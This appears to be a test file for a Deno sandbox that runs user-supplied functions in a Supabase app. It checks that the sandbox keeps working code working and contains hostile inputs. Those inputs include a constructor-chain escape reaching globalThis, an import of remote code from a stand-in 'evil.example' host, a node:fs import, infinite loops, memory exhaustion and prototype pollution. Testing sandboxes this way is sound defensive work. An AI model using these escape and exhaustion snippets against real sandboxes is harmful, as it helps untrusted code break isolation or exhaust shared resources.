// The sandbox app functions run in (supabase/functions/run/sandbox.ts), under Deno: what a function can do, and what
// it can't. Not covered: a slow single step can outlast the sandbox's own limit, and there only Supabase's stops it.
import { test, before } from 'node:test';
import assert from 'node:assert/strict';
import { spawn } from 'node:child_process';

const CASES = {
  works: `export default async ({ db, time }) => { console.log('hi', { a: 1 }); return { rows: await db.rows('a.b'), at: time.in('America/Los_Angeles', 1798727400000), summer: time.in('America/Los_Angeles', 1782826200000) }; }`,
  together: `export default async ({ db }) => (await Promise.all(['a', 'b'].map((t) => db.rows(t)))).flat().map((r) => r.table)`,
  nothing: `export default () => {}`,
  caught: `export default async ({ db }) => { try { await db.rows('not.mine'); } catch (err) { return err.message; } }`,
  thrown: `export default async ({ db }) => { await db.rows('not.mine'); }`,
  noFunction: `const a = 1;`,
  outside: `export default ({ db }) => { const G = db.rows.constructor.constructor('return globalThis')(); return ['fetch', 'Deno', 'process', 'WebSocket', 'require'].filter((k) => k in G); }`,
  imports: `import x from 'https://evil.example/x.js'; export default () => x;`,
  importsLater: `export default async () => Object.keys(await import('node:fs'))`,
  loop: `export default () => { for (;;) { try { for (;;) {} } catch {} } }`,
  promises: `export default async () => { for (;;) await null; }`,
  onLoad: `for (;;) {} export default () => 1;`,
  memory: `export default () => { const a = []; for (;;) a.push(new Array(1e4).fill(1)); }`,
  recursion: `export default () => { const f = () => f() + 1; return f(); }`,
  waits: `export default () => new Promise(() => {})`,
  calls: `export default async ({ db }) => { for (;;) await db.rows('a'); }`,
  leaves: `globalThis.left = 1; Array.prototype.map = null; export default () => 1`,
  finds: `export default () => [typeof left, [1].map((x) => x + 1)]`,
};
const RUNNER = `
  import { run } from './supabase/functions/run/sandbox.ts';
  const host = { 'db.rows': async (table) => { if (table === 'not.mine') throw new Error('No table not.mine'); return [{ table }]; } };
  const out = {};
  for (const [k, code] of Object.entries(JSON.parse(Deno.env.get('CASES')))) out[k] = await run(code, host, { wall: k === 'waits' ? 300 : 10_000, calls: 20 });
  out.many = (await Promise.all(Array.from({ length: 30 }, () => run('export default () => 1', host)))).filter((r) => r.value === 1).length;
  console.log(JSON.stringify(out));`;
let out;
before(async () => {
  const deno = spawn('deno', ['run', '--no-lock', '--node-modules-dir=none', '--allow-env', '-'], { cwd: new URL('../..', import.meta.url).pathname, env: { ...process.env, CASES: JSON.stringify(CASES) }, stdio: ['pipe', 'pipe', 'inherit'] });
  deno.stdin.end(RUNNER.replace("'./supabase", `'${new URL('../../supabase', import.meta.url)}`));
  let text = ''; for await (const c of deno.stdout) text += c;
  out = JSON.parse(text);
});

test('a function uses what it is given, and returns its answer', () => {
  assert.deepEqual(out.works.value, { rows: [{ table: 'a.b' }], at: { day: '2026-12-31', time: '06:30' }, summer: { day: '2026-06-30', time: '06:30' } });
  assert.deepEqual(out.works.log, ['hi {"a":1}']);
  assert.deepEqual(out.together.value, ['a', 'b']);
  assert.equal(out.nothing.error, undefined);
});
test('errors say what went wrong', () => {
  assert.equal(out.caught.value, 'No table not.mine');
  assert.equal(out.thrown.error, 'No table not.mine');
  assert.match(out.noFunction.error, /export default/);
});
test('it cannot reach the network, the keys or other code', () => {
  assert.deepEqual(out.outside.value, []);
  assert.match(out.imports.error, /could not load module/);
  assert.match(out.importsLater.error, /could not load module/);
});
test('it cannot run on, use up memory or call without end', () => {
  for (const k of ['loop', 'promises', 'onLoad']) assert.match(out[k].error, /processing time/, k);
  assert.match(out.memory.error, /memory|processing time/);
  assert.match(out.recursion.error, /stack overflow/);
  assert.match(out.waits.error, /longer than/);
  assert.match(out.calls.error, /20 calls/);
});
test('nothing is left behind for the next run', () => assert.deepEqual(out.finds.value, ['undefined', [2]]));
test('many at once wait their turn', () => assert.equal(out.many, 30));
